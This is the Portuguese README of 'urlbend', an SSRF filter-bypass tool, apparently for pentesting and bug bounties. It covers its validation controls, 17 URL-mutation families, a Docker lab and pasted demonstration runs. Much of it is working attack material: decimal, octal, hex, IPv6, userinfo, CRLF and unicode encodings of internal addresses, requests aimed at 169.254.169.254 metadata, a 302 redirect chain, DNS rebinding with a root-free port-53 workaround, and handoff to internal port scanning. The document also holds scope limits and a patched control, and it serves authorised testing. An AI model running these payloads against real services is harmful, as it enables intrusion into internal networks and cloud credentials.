# urlbend — a mesma URL interna, escrita de 40 jeitos, até o validador aceitar uma

Para **SSRF pelo bypass do validador de URL** (CWE-918) e pelo **TOCTOU do
redirect/rebinding** (CWE-367): o campo que recebe URL (webhook, importador,
preview de link, avatar por URL, callback de OAuth) tem um filtro, e a pergunta
é qual escrita desse mesmo destino interno o filtro deixa passar.

É a metade da frente que faltava ao par `ssrfscan`/`gopherpwn`: eles varrem e
exploram *depois* que existe um SSRF confirmado. O `urlbend` é o que **fura o
filtro e prova a entrega**, e depois entrega ao `ssrfscan` a linha pronta.

```bash
# webhook de SaaS, coletor e redirecionador embutidos no próprio processo
urlbend -u 'http://alvo/v1/webhooks' -X POST -H 'Content-Type: application/json' \
    -d '{"name":"x","endpoint":"http://exemplo.invalid/"}' -inj json:endpoint \
    -alvo http://127.0.0.1:8081/ -embutido -redir

# a requisição crua do Burp, coletor externo (oobcatch) já de pé
urlbend -f cadastro.txt -inj json:config.url \
    -alvo http://169.254.169.254/latest/meta-data/ \
    -oob http://198.51.100.7:8000 -oob-log ./oob-logs -rate 5 -bounty

# não sei qual campo recebe a URL: pergunte à requisição
urlbend -f cadastro.txt -listar

# allowlist: dê a ela o host que o validador comprovadamente aceita
urlbend -f cadastro.txt -inj json:endpoint -alvo http://127.0.0.1:9081/ \
    -embutido -redir -permitido alvo-legitimo.com

# alvo sem egress: oráculo de tempo, com par de portas de CONTROLE
urlbend -u 'http://alvo/v1/preview?src=x' -inj query:src -cego \
    -alvo 'http://2130706433:PORT/' -pares 8081,49999 -p 22,3306,6379 -rep 11
```

## A prova

**O hit com o nonce da execução.** O nonce são 8 hex sorteados por candidato
(`u3f9ab210`); ele viaja dentro da URL cadastrada e volta na requisição que o
*fetcher do alvo* faz ao coletor. O alvo não produz essa requisição sozinho, e
não teria como adivinhar o marcador — são 2³² por candidato.

O que **não** é prova:

- **`201 Created` não é prova.** Aceitação diz que o validador deixou passar,
  não que alguém discou. Na saída isso aparece como `aceitos SEM hit`, e o
  encerramento chama a diferença pelo nome: *cobertura incompleta*, não alvo limpo.
- **`500` não é achado.** Erro do alvo é erro do alvo.
- A correlação não é feita pelo path — o alvo reescreve path (colapsa `//`, corta
  query, decodifica `%2e`). O nonce é procurado pela regex `\bu[0-9a-f]{8}\b`
  sobre a linha de requisição inteira, o `Host` e **todos** os cabeçalhos do hit.
  É por isso que a família `crlf`, que entrega o marcador dentro de um header
  injetado, ainda correlaciona.

E o limite honesto do achado, escrito dentro do próprio texto do finding: **isto
prova que a requisição interna foi EMITIDA, não que ela teve sucesso.**

## Os quatro controles

Nada é enviado ao alvo antes deles. Cada um tem o seu motivo de parada impresso
por extenso, e a mensagem diz **de quem é o defeito**.

| controle | o que exige | se falha |
|---|---|---|
| **C0** | o coletor registra a **minha** própria requisição | o defeito é do coletor (porta, NAT, `-only` do oobcatch). Para, e **nenhuma requisição foi ao alvo** |
| **C1** | o IP interno **literal** é RECUSADO, duas vezes, com o mesmo resultado | aceito → não há filtro: sai **um** achado (`ssrf-sem-filtro`) e a matriz é abortada. Resultados diferentes nas duas → decisão não determinística, para |
| **C2** | uma URL pública benigna é **aceita E CHEGA** ao coletor | aceita e não chega → a corrida não aconteceu, e nenhum "sem hit" dela significa nada. Recusada também → o oráculo não distingue nada, para |
| **C3** | `invalid` / público / `nip.io` decidem a **classe** do filtro | reordena a fila de famílias; rodar `dns` contra filtro de literal é gastar requisição |

C1 aceito **e** C2 aceito é o caso do enunciado "aceita as duas": não há
validador, e isso é outro achado, com outra severidade (`high`, `ssrf-sem-filtro`,
uma linha em vez de quarenta). C1 recusado **e** C2 recusado é "recusa as duas":
o oráculo não distingue nada e a ferramenta **para** — a menos que se diga
`-so-aceitacao`, e aí ela avisa, em cada saída, que mediu só o validador.

A tabela verdade de C3:

| invalid | público | nip.io | classe | o que a fila prioriza |
|---|---|---|---|---|
| aceito | aceito | aceito | `literal` | dec, oct, hex, curto, v6map… (blacklist por string) |
| aceito | aceito | recusa | `resolve-dns` | redirect, rebind, userinfo, sufixo (ele resolve e checa o IP) |
| recusa | aceito | recusa | `resolve-dns-estrito` | redirect, rebind, userinfo, encode |
| — | recusa | — | `allowlist` | sufixo, userinfo, encode, pontofinal |

## As 17 famílias

Cada candidato existe em até dois **papéis**, e é a diferença entre eles que faz
a ferramenta provar alguma coisa:

- **interno** — a mutação aplicada ao `-alvo`. Mede o **validador**.
- **coletor** — a mesma mutação aplicada ao endereço do **meu** coletor. Mede o
  **cliente**: o hit prova que o fetcher resolve e disca aquela forma.

Aceito no papel interno **+** hit no papel coletor = `high`. Só o primeiro = `med`,
e o texto do achado diz qual metade falta.

| família | o que explora |
|---|---|
| `dec` `oct` `hex` `curto` | o `inet_aton(3)` aceita decimal, octal, hex e as formas de 2 e 3 partes; o `net.ParseIP` do Go e o `net.isIP` do Node **não** — o validador conclui "não é IP, logo é hostname, logo permito". Em alvo loopback, `curto` também emite `0.0.0.0` e o `0` cru (**0.0.0.0-day**, Oligo 2024), que alcançam o loopback e a blacklist quase nunca cobre |
| `v6map` `v6alt` | `[::ffff:127.0.0.1]`, `[::ffff:7f00:0001]`, `[::1]`, a forma longa |
| `userinfo` | o lado errado do `@`: `http://ok.permitido@127.0.0.1/`; e as formas de parser-differential de Orange Tsai — `permitido@permitido@alvo` (dois `@`), `permitido\@alvo` (barra invertida antes do `@`) e o espelho `?@permitido` do `#@` |
| `sufixo` | `endsWith` sobre a URL inteira ou sobre o host: `…/x/.permitido`, `permitido.meu-dominio` |
| `pontofinal` | o ponto final de FQDN, que o dial normaliza e a blacklist de string não |
| `unicode` | dígitos circulados e de largura total, que o NFKC devolve em ASCII **depois** da decisão |
| `encode` | `%2f`/`%252f` no userinfo, `http:%2f%2f…` |
| `crlf` | `%0d%0a` no host: quebra a requisição do fetcher |
| `dns` | nome público que resolve para dentro (`127-0-0-1.nip.io`) |
| `esquema` | `//host`, `http:/\/\host`, caixa trocada, a barra `／` de largura total (U+FF0F, some no NFKC), `file:`, `gopher:` |
| `porta` | zeros à esquerda na porta |
| `redirect` | a cadeia 302 — abaixo |
| `rebind` | DNS rebinding com TTL 0 — abaixo |

Família que não se aplica é **pulada com motivo**, e o motivo aparece no
encerramento como *NÃO testado*: `dec: o -alvo não é um IPv4 literal`,
`sufixo: sem -permitido`, `rebind: sem -rebind`.

## A cadeia 302: a prova que não precisa de DNS nenhum

```
/h1/<nonce>  →  302  Location: <base>/h2/<nonce>
/h2/<nonce>  →  302  Location: <-alvo>
```

Só `/h1/<nonce>` foi cadastrado. `/h2/<nonce>` **nunca apareceu** em requisição
alguma que o alvo tenha validado — um hit ali significa, necessariamente, que o
entregador seguiu um `Location:` sem revalidar o destino.

E ela não amplifica: o contador de hops é rígido, **no máximo dois 302 por
nonce**, depois disso a resposta é 200. Uma ferramenta de SSRF que redireciona
sem contador é um refletor de DDoS com `-h` bonito.

Quando chega `/h1` e não chega `/h2`, a ferramenta diz isso e **não** emite
achado: "o entregador busca, e não segue o Location — isso é o C2 de novo".

## `-cego`: quando o alvo não tem egress

Sem coletor não há hit, e sem hit não há prova vinda de fora. Sobra o **tempo**
da resposta do próprio cadastro — e tempo isolado não é oráculo. Por isso este
modo tem dois controles próprios, e nenhum é opcional:

- **C1'** — a escrita que você deu em `-alvo` tem de ser **aceita**. Se ela for
  recusada, o que se mediria era a velocidade de o validador dizer "não", igual
  para porta aberta e fechada. A ferramenta para e diz qual escrita usar.
- **o par** — `-pares <âncora aberta>,<porta alta fechada>`. Se os intervalos
  interquartis das duas de controle se tocam, não há oráculo: para.

Porta que não se separa da **fechada** não vira achado — sai como *sem veredito*
e entra na lista do que **não** foi testado. É o mesmo critério do `-closed` do
`ssrfscan`.

Este modo **não** roda C0/C2/C3: eles existem para provar o canal de entrega, e
canal de entrega é justamente o que ele assume ausente.

## `-rebind`: opt-in, e não roda pela metade

O candidato de DNS rebinding só é gerado com `-rebind` **e** `-rebind-zona <zona
sua, autoritativa, com TTL 0>`. Sem a zona verificada, a família é pulada com
motivo — meia-execução aqui produziria silêncio indistinguível de "não vulnerável".

A prova do rebinding é a **segunda consulta DNS** chegando ao seu servidor e a
requisição HTTP seguinte batendo no loopback do alvo: a janela entre a VALIDAÇÃO
e o USO, literal.

**A porta 53 é privilegiada.** Um servidor autoritativo precisa dela, e o sandbox
do operador (e qualquer conta sem root) não consegue fazer `bind` abaixo de 1024.
O contorno que esta casa usa é um **contêiner Docker com `--net=host`**: o
contêiner herda a pilha de rede da máquina e o processo dentro dele é root do
próprio namespace, então a 53 abre sem `sudo` no host.

```bash
docker run --rm --net=host -v "$PWD/zona:/zona" seu-dns-autoritativo \
    -zona rb.exemplo.com -ttl 0 -alterna 198.51.100.7,127.0.0.1
```

O mesmo contorno vale para o coletor em porta baixa (80/443). **Este caminho não
foi exercido nesta validação** — veja *o que a ferramenta não faz*.

## Encaixe no `ctfmotor`

A `ruleSSRFScan` (`ctfmotor/rules.go:2170`) espera um `finding` com
`ftype=ssrf-candidate` e uma `url` contendo o marcador `PORT`; hoje só um humano
marca isso à mão. O `urlbend` emite o fato assim que uma família de mutação fura
o filtro:

```json
{"kind":"finding","tool":"urlbend","ftype":"ssrf-candidate","sev":"info",
 "title":"SSRF confirmada (dec): entrada pronta para o ssrfscan varrer a rede interna",
 "url":"http://127.0.0.1:9080/v1/preview/literal?src=http%3A%2F%2F2130706433%3APORT%2F",
 "alvo":"127.0.0.1"}
```

Três decisões que valem explicar:

- **`detail` fica vazio de propósito.** A regra repassa `f.Detail` como `-closed`
  do `ssrfscan`; um texto explicativo ali viraria um marcador de porta fechada
  inventado. O consumidor é máquina.
- **Fora de `GET` + `query:`, o fato não sai.** A regra só repassa `-u`, e um
  fato que o consumidor não consegue executar é pior que fato ausente. Nesse
  caso sai um `log` de aviso e a linha completa (com `-X`/`-d`/`-H`) vai no
  `cmds` do achado.
- **O achado de `redirect` não vira fato.** O `ssrfscan` troca `PORT` a cada
  requisição e a cadeia 302 gasta um nonce por candidato: o `/h1` já usado não
  redireciona de novo. O achado vale por si; o fato espera uma família de mutação.

## NDJSON (`-json`)

Contrato de [`EVENTOS.md`](../EVENTOS.md). Primeira linha `begin`, última **sempre**
`end` — inclusive no caminho de erro, com `ok:false`, `err` e saída ≠ 0.

| kind | quando |
|---|---|
| `urlcand` | um candidato enviado: `fam`, `url`, `nonce`, `ponto`, `aceito`, `status`, `len`, `ms`, `papel`, `controle`? |
| `urlhit` | um hit correlacionado: `nonce`, `hop` (`direto`/`h1`/`h2`/`rebind`), `url_pedida`, `src_ip`, `ua`?, `hdrs`?, `tardio`? |
| `filtroclass` | a classe decidida por C3, com a evidência e as famílias puladas |
| `finding` | `ssrf-filtro-furado`, `ssrf-redirect-nao-revalidado`, `ssrf-rebind-aceito`, `ssrf-sem-filtro`, `ssrf-porta-interna`, `ssrf-egress-confirmado`, `ssrf-entrega-nao-comprovada`, `ssrf-candidate` |
| `end` | `aceitos`, `hits`, `aceitos_sem_hit`, `achados`, `bypass`, `classe`, `espera_ms`, `drain_ms`, `gatilho`, `limpos`, `rate_limited`? |

`achados` e `bypass` são diferentes de propósito: `ssrf-egress-confirmado`,
`ssrf-entrega-nao-comprovada` e `ssrf-candidate` dizem o que a execução
**conseguiu medir**, não que o alvo está furado. Um endpoint corrigido termina
com `achados:1, bypass:0` — e o aviso final de cobertura continua impresso.

## O laboratório

[`labs/lab-prog-urlbend`](../../labs/lab-prog-urlbend/) sobe o SaaS de mentira
com sete validadores no mesmo binário, escolhidos pelo path — cada um reduzido
ao mínimo que reproduz um defeito real de disco:

| variante | validador | vem de |
|---|---|---|
| `estrito` | resolve, recusa interno, **RE-CHECA na entrega** e recusa redirect | o **controle negativo**: o endpoint corrigido |
| `cadastro` | a mesma checagem, **só no cadastro**; o worker segue redirect | kong ACH-001 |
| `literal` | blacklist por string do host | desafio-14 |
| `allow` | `HasSuffix(urlInteira, ".lab-ok.test")` | box_private |
| `allow2` | `HasSuffix(host, "lab-ok.test")` | a irmã |
| `userinfo` | `host := split(u.Host, "@")[0]` | o clássico |
| `pontofinal` | blacklist por string, e o dial normaliza o ponto final | omnicell ACH-003 |

O **entregador** do lab resolve como `getaddrinfo(3)`/`inet_aton(3)`, não como o
resolvedor puro do Go: um lab que usasse só o Go nunca discaria
`http://2130706433/`, e a família `dec` nunca teria hit. E o que ele considera
"público" é declarado em `-publico` (padrão `127.7.7.7`) — sem sair da máquina não
existe endereço público de verdade, e sem um deles o C2 não fecha.

```bash
cd labs/lab-prog-urlbend && docker compose up --build -d   # API em 127.0.0.1:9080
```

`network_mode: host` não é preguiça: em rede bridge o contêiner não enxerga o
`127.7.7.7` do operador, C2 não fecha e a corrida inteira vira nula.

## A demonstração, colada

Saída literal das duas execuções contra o `lab-prog-urlbend` em Docker. É o mesmo
comando nas duas; só muda a variante do path.

### O alvo vulnerável — ele acha

```
$ ./urlbend -u 'http://127.0.0.1:9080/v1/webhooks/literal' -X POST \
      -H 'Content-Type: application/json' \
      -d '{"name":"x","endpoint":"http://exemplo.invalid/"}' -inj json:endpoint \
      -alvo http://127.0.0.1:9081/ -embutido -redir \
      -redir-port 9040 -redir-base http://127.7.7.7:9040 \
      -espera 6s -drain 6s -rate 20 \
      -id json:id -limpar -del 'http://127.0.0.1:9080/v1/webhooks/{{id}}'

urlbend 1.0
cadastro : POST http://127.0.0.1:9080/v1/webhooks/literal (corpo 49 bytes)
ponto    : json:endpoint
alvo     : http://127.0.0.1:9081/
coletor  : http://127.7.7.7:9040 (servidor embutido em http://127.7.7.7:9040)

C0 ok   : o coletor registrou a minha própria requisição em 0 ms (direto de 127.0.0.1)
C1 ok   : o literal interno foi RECUSADO (400) — existe filtro, e há bypass a procurar
C2 ...  : controle benigno aceito (201) — aguardando o hit por 6s
C2 ok   : o hit chegou de 127.0.0.1 (lab-fetcher/1.0 (Go-http-client)) em 47 ms — existe fetcher na rede do alvo
C3 ok   : classe do filtro = literal
                                    [... 35 candidatos em 17 famílias ...]

[HIGH] família dec: escrita aceita onde o literal equivalente foi recusado
  aceita  : http://2130706433:9081/?uec11dbf7 → 201 aceito
  recusada: http://127.0.0.1:9081/?u2a091c50 → 400 RECUSADO {"error":"host proibido: 127.0.0.1"}
  HIT correlacionado: GET /dec/ua4f46166 HTTP/1.1 de 127.0.0.1 (lab-fetcher/1.0 (Go-http-client)) — o mesmo formato de escrita, apontado
  ao meu coletor, foi REALMENTE buscado pelo fetcher do alvo. O validador aceita a escrita
  e o cliente sabe discá-la: as duas metades.
  (IPv4 como inteiro decimal (inet_aton))
  $ ssrfscan -u 'http://127.0.0.1:9080/v1/webhooks/literal' -X POST -d '{"endpoint":"http://2130706433:PORT/","name":"x"}' -H 'Content-Type: application/json' -json

[HIGH] o entregador segue Location sem revalidar o destino
  cadastrado: http://127.7.7.7:9040/h1/<nonce>
  chegou /h1/<nonce> de 127.0.0.1 (lab-fetcher/1.0 (Go-http-client))
  chegou /h2/<nonce> de 127.0.0.1 — e /h2 NUNCA apareceu em requisição alguma que o alvo tenha validado.
  Logo, o entregador seguiu um Location: que não passou pelo validador. O próximo
  salto da cadeia aponta para http://127.0.0.1:9081/.
  O que isto NÃO prova: que a requisição interna teve SUCESSO — prova que ela foi EMITIDA.

─── encerramento ───────────────────────────────────────────────
candidatos enviados: 40   aceitos: 32   com hit: 11   aceitos SEM hit: 21
achados: 13 (bypass: 12)   hits totais: 13   recursos apagados: 32
NÃO testado (famílias puladas): userinfo: sem -permitido; sufixo: sem -permitido; rebind: sem -rebind
NÃO testado: DNS rebinding (-rebind desligado; exige zona autoritativa sua)
NÃO testado: portas internas por oráculo de tempo (-cego desligado)

32 candidato(s) aceito(s), 11 hit(s), e nenhum gatilho foi disparado: se o entregador
é dirigido por evento, este teste mediu apenas o CADASTRO. Use -gatilho.

LEITURA OBRIGATÓRIA: 21 aceitos sem hit é COBERTURA INCOMPLETA, não alvo limpo.
```

7 achados `high` (as famílias `dec`, `oct`, `hex`, `curto`, `v6map`, `dns` com hit
correlacionado, mais a cadeia 302) e 5 `med` (`v6alt`, `pontofinal`, `unicode`,
`encode`, `esquema`: o validador aceitou, o cliente não discou).

### O alvo corrigido — ela NÃO acha

O mesmo comando com `estrito` no lugar de `literal`. Este endpoint re-resolve e
re-checa o destino **na hora da conexão** e recusa redirect:

```
urlbend 1.0
cadastro : POST http://127.0.0.1:9080/v1/webhooks/estrito (corpo 49 bytes)
...
C0 ok   : o coletor registrou a minha própria requisição em 0 ms (direto de 127.0.0.1)
C1 ok   : o literal interno foi RECUSADO (400) — existe filtro, e há bypass a procurar
C2 ok   : o hit chegou de 127.0.0.1 (lab-fetcher/1.0 (Go-http-client)) em 69 ms — existe fetcher na rede do alvo
C3 ok   : classe do filtro = resolve-dns-estrito

classe do filtro: resolve-dns-estrito
  C1 literal: http://127.0.0.1:9081/?u09ca8192 → 400 RECUSADO {"error":"destino interno não permitido: 127.0.0.1"}
                                    [... 35 candidatos, 34 recusados ...]

redirect: chegou /h1/ue9ad124c mas NÃO /h2 — o entregador busca, e não segue o Location.
          Isso é o C2 de novo, e não diz nada sobre revalidação de redirect.

─── encerramento ───────────────────────────────────────────────
candidatos enviados: 40   aceitos: 6   com hit: 6   aceitos SEM hit: 0
achados: 1 (bypass: 0)   hits totais: 7   recursos apagados: 6
NÃO testado (famílias puladas): rebind: sem -rebind; userinfo: sem -permitido; sufixo: sem -permitido
NÃO testado: DNS rebinding (-rebind desligado; exige zona autoritativa sua)
NÃO testado: portas internas por oráculo de tempo (-cego desligado)

Nenhum bypass encontrado NÃO quer dizer seguro: veja acima o que não foi testado.
```

**Zero bypass, e ainda assim ela não diz "seguro".** O único achado é o `med` do
C2 — que existe um fetcher buscando URL do usuário, o que é verdade sobre a
arquitetura e não é defeito. Os 6 aceitos com hit são o controle C2, a cadeia
`/h1` (buscada, não seguida) e as formas que apontam para o **meu** coletor, que
o validador aceita porque ele é público de verdade. `aceitos SEM hit: 0`: não
sobrou candidato ambíguo.

### O oráculo de tempo, e quando ele se recusa a opinar

```
$ ./urlbend -u 'http://127.0.0.1:9080/v1/preview/literal?src=x' -inj query:src -cego \
      -alvo 'http://2130706433:PORT/' -pares 9081,49999 -p 22,9080,3306,9081,6379 -rep 11

urlbend 1.0 (modo cego: oráculo de tempo, sem coletor)
C1' ok  : a escrita dada em -alvo é ACEITA (201) — há o que medir

controle: âncora 9081  mediana 41 ms  IQR [41, 41]
controle: fechada 49999  mediana 0 ms  IQR [0, 1]
  22     mediana 0 ms  IQR [0, 0]  sem veredito
  9080   mediana 0 ms  IQR [0, 1]  sem veredito
  3306   mediana 0 ms  IQR [0, 0]  sem veredito
  6379   mediana 0 ms  IQR [0, 0]  sem veredito

sem veredito (caíram na faixa de sobreposição do par de controle): 22,9080,3306,6379
oráculo de tempo: 66 medições em 6 portas (2 de controle)
```

A 9080 **está aberta** — é a própria API do lab — e mesmo assim não virou achado:
ela responde em 0 ms, indistinguível da porta fechada de controle. Sai como *sem
veredito* e entra na lista do que não foi testado. Chamar isso de "porta fechada"
seria inventar.

E com a escrita errada em `-alvo`, ela nem começa:

```
$ ./urlbend ... -cego -alvo 'http://127.0.0.1:PORT/' -pares 9081,49999

SEM ORÁCULO POSSÍVEL: o validador RECUSOU a escrita que você deu em -alvo.
        http://127.0.0.1:80/?u2534e922 → 400 RECUSADO {"error":"host proibido: 127.0.0.1"}
        O modo cego mede o TEMPO da resposta do CADASTRO, e cadastro recusado não
        chega a discar porta nenhuma: o que se mediria era a velocidade de o
        validador dizer não, igual para porta aberta e para porta fechada.
        Rode primeiro SEM -cego, veja qual escrita o validador aceita, e volte
        com o -alvo naquela escrita — por exemplo:
          -alvo 'http://2130706433:PORT/'
$ echo $?
1
```

### O fato entregue ao motor, consumido de verdade

```
$ ./urlbend -u 'http://127.0.0.1:9080/v1/preview/literal?src=x' -inj query:src \
      -alvo http://127.0.0.1:9081/ -embutido -redir ... -json | grep ssrf-candidate
{"alvo":"127.0.0.1","ftype":"ssrf-candidate","kind":"finding","sev":"info",
 "title":"SSRF confirmada (dec): entrada pronta para o ssrfscan varrer a rede interna",
 "tool":"urlbend","url":"http://127.0.0.1:9080/v1/preview/literal?src=http%3A%2F%2F2130706433%3APORT%2F"}

$ ssrfscan -u 'http://127.0.0.1:9080/v1/preview/literal?src=http%3A%2F%2F2130706433%3APORT%2F' \
      -p 9081,9080,49999,22
ssrfscan 1.0 :: ... :: 1 host(s) x 4 porta(s) :: 20 simultâneas
[*] baseline (porta fechada): status 201, 47 bytes, 0ms — "{\"fetched\":true,\"upstream_status\":-2,\"bytes\":0}"
[+] 127.0.0.1         9080  diferente da baseline (status 201, 50 bytes)
[+] 127.0.0.1         9081  diferente da baseline (status 201, 49 bytes)
[fim] 2 resposta(s) divergente(s) em 0.0s
# portas internas candidatas: 9080,9081
```

## Como isto foi validado

Contra o `lab-prog-urlbend` rodando em Docker (`network_mode: host`), coletor e
redirecionador embutidos, `-rate 20`, `-espera 6s -drain 6s`. Todos os números
abaixo são de execuções reais desta versão.

| experimento | resultado medido |
|---|---|
| variante **`literal`** (blacklist por string) | 40 candidatos, **32 aceitos**, 11 com hit, 21 aceitos sem hit → **13 achados, 12 bypass**, 13 hits, 32 recursos apagados |
| — famílias que furaram **com hit** (`high`) | `dec`, `oct`, `hex`, `curto`, `v6map`, `dns` e a **cadeia 302** (`/h1` **e** `/h2` chegaram) |
| — famílias aceitas **sem hit** (`med`) | `v6alt`, `pontofinal`, `unicode`, `encode`, `esquema` — o texto do achado diz que falta a metade da entrega |
| variante **`estrito`** (o endpoint corrigido) | 40 candidatos, **6 aceitos**, 6 com hit, **0 aceitos sem hit** → **1 achado, 0 bypass** |
| — o que sobrou no corrigido | só `ssrf-egress-confirmado` (o C2: existe fetcher). Nenhum `ssrf-filtro-furado`, nenhum `ssrf-redirect-*`; `/h1` chegou e `/h2` **não** |
| variante **`allow`** + `-permitido lab-ok.test` | classe **`allowlist`**, 49 candidatos, 3 aceitos → **1 bypass** (`sufixo`, com hit), e o `cmds` preserva o truque: `…:PORT/x/.lab-ok.test` |
| **`-cego`** contra `/v1/preview` | âncora **9081: mediana 41 ms, IQR [41, 41]**; fechada **49999: 0 ms, IQR [0, 1]** → oráculo válido; 66 medições em 6 portas; **22, 9080, 3306 e 6379 sem veredito** e listadas como não testadas |
| **`-cego`** com escrita que o validador recusa | para antes de medir: *"o que se mediria era a velocidade de o validador dizer não"*, exit **1** |
| **C0** com coletor inalcançável | para com *"o defeito é do coletor, não do alvo"*, exit **1**, **nenhuma requisição enviada ao alvo** |
| **C2** recusando interno **e** externo (`allow` sem `-permitido`) | para com *"o oráculo não distingue NADA"*, exit **1** |
| freio com `-alvo http://8.8.8.8/` | recusado: *"IP PÚBLICO de terceiro"*, exit **1**, sem flag para forçar |
| freio com `-alvo http://134744072/` (8.8.8.8 em decimal) | recusado também — o freio decodifica as mesmas escritas que o gerador emite |
| fato `ssrf-candidate` → `ssrfscan` | `ssrfscan -u '…src=http%3A%2F%2F2130706433%3APORT%2F' -p 9081,9080,49999,22` achou **9080 e 9081** |
| `-json` no caminho de erro (host inexistente) | `begin` primeiro, `end` por último com `ok:false`, `err`, `count:4`, `dur_ms:4603`, exit **1** |
| `./urlbend --flag-que-nao-existe` | ajuda no **stderr**, stdout **vazio**, exit **2** |
| `go vet ./...` | limpo (o lab tinha 3 avisos: `DialContext` declarado com interface anônima em vez de `context.Context`) |
| `go test -race ./...` | **23 testes, ok em 11,2 s** |

Os dois testes que importam:

- `TestVulneravelAcha` — contra o validador de blacklist, exige `ssrf-filtro-furado`
  **com severidade `high`** (isto é: com hit correlacionado, não só aceitação) e
  `ssrf-redirect-nao-revalidado`.
- `TestCorrigidoNaoAcha` — contra o validador que revalida no dial e recusa
  redirect, exige a **ausência** de `ssrf-filtro-furado`, `ssrf-redirect-nao-revalidado`,
  `ssrf-sem-filtro`, `ssrf-rebind-aceito` e `ssrf-porta-interna`, **e** exige que
  `ssrf-egress-confirmado` tenha saído: sem C2 fechado, o silêncio seria falta de
  medição, não ausência de defeito.

Os SaaS de mentira do teste são herméticos — nenhum DNS de verdade é consultado.
Teste que depende de `nip.io` responder é teste que quebra no avião.

## O que a ferramenta NÃO faz

- **Não prova que a requisição interna teve sucesso.** Prova que ela foi
  **emitida**, com um destino que o validador não devia ter aceitado. Ler a
  resposta interna é trabalho do `ssrfscan`/`gopherpwn`, com a linha que o
  `cmds` do achado entrega pronta.
- **Não adivinha qual campo recebe URL.** Isso é julgamento. `-listar` enumera os
  pontos marcáveis e cala a boca; sem `-inj` ela imprime a lista e sai com 2.
- **Não sobe coletor externo.** Isso é o `oobcatch`. Ela lê o diretório de hits ou
  o NDJSON dele (`-oob-log`), ou sobe um coletor **no próprio processo**
  (`-embutido`) quando o alvo alcança a sua máquina.
- **`-rebind` nunca foi exercido de ponta a ponta nesta validação.** Ele exige uma
  zona autoritativa sua com TTL 0, e o servidor de DNS não vem nesta ferramenta.
  O candidato é gerado e o hit é correlacionado pelo rótulo do host; a segunda
  resolução e a batida no loopback do alvo **não foram medidas aqui**. Sem
  `-rebind-zona`, a família é pulada com motivo.
- **O `cmds` reproduz a injeção, não garante oráculo para o `ssrfscan`.** Contra o
  endpoint de webhook (assíncrono, `201` para tudo) o `ssrfscan` roda e não acha
  nada — porque não há diferença de resposta a medir, não porque não haja porta.
  A varredura interna precisa de um ponto **síncrono** (um `/preview`, um
  importador que devolve o conteúdo). Isso está medido: pelo `/v1/preview` do lab
  ele achou 9080 e 9081; pelo `/v1/webhooks` ele achou 0.
- **Só o primeiro `-inj` é usado.** Vários pontos na mesma execução ficaram de
  fora; a ferramenta avisa no stderr qual escolheu.
- **Um único candidato por família por papel** — ela é uma tabela de ~45
  requisições, não um fuzzer. Escrita nova exige família nova.
- **`aceitos sem hit` é cobertura perdida, não alvo limpo**, e o encerramento
  repete isso toda vez. Entregador dirigido por evento (`-gatilho`), recurso que
  precisa de ativação, entrega em lote (`-drain`) e ausência de egress (`-cego`)
  são as quatro causas, em ordem de frequência, e estão impressas na mensagem.
- **Nada encontrado nunca vira "é seguro".** O encerramento lista o que **não** foi
  testado: famílias puladas e por quê, o que `-x` excluiu, rebinding desligado,
  oráculo de tempo desligado, portas sem veredito.

## Cuidado de escopo

- `-alvo` **só** aceita destino interno por construção (loopback, RFC1918,
  100.64/10, 169.254/16, `*.internal`, `*.local`, `*.svc.cluster.local`,
  `metadata.google.internal`) — inclusive escrito em decimal/octal/hex — ou um
  endereço **seu**, declarado em `-oob`/`-redir-base`. **Não há flag para forçar.**
  Apontar o fetcher de um alvo para o servidor de um terceiro é refletor de DDoS.
- `-rate` tem **teto duro de 20 req/s**, e o padrão é 5. Uma corrida inteira são
  ~45 requisições de escrita: é uma tabela, não fuzzing.
- No máximo **dois 302 por nonce**. Sem contador, um fetcher em laço viraria laço
  infinito por culpa da ferramenta.
- `-bounty` liga `-limpar` (cada recurso criado é apagado com `DELETE`; use `-id`
  e, quando o `DELETE` não for `<url de cadastro>/<id>`, `-del`) e **recusa
  `-alvo` apontando para caminho de credencial** (`security-credentials`,
  `/token`, `computeMetadata/.../service-accounts`). Alcançabilidade é o que se
  prova; a chave da AWS de outra empresa é segredo de terceiro e o relatório não
  precisa dela — use o índice: `/latest/meta-data/`.
- 40 webhooks órfãos na conta do alvo é sujeira que o relatório não explica.
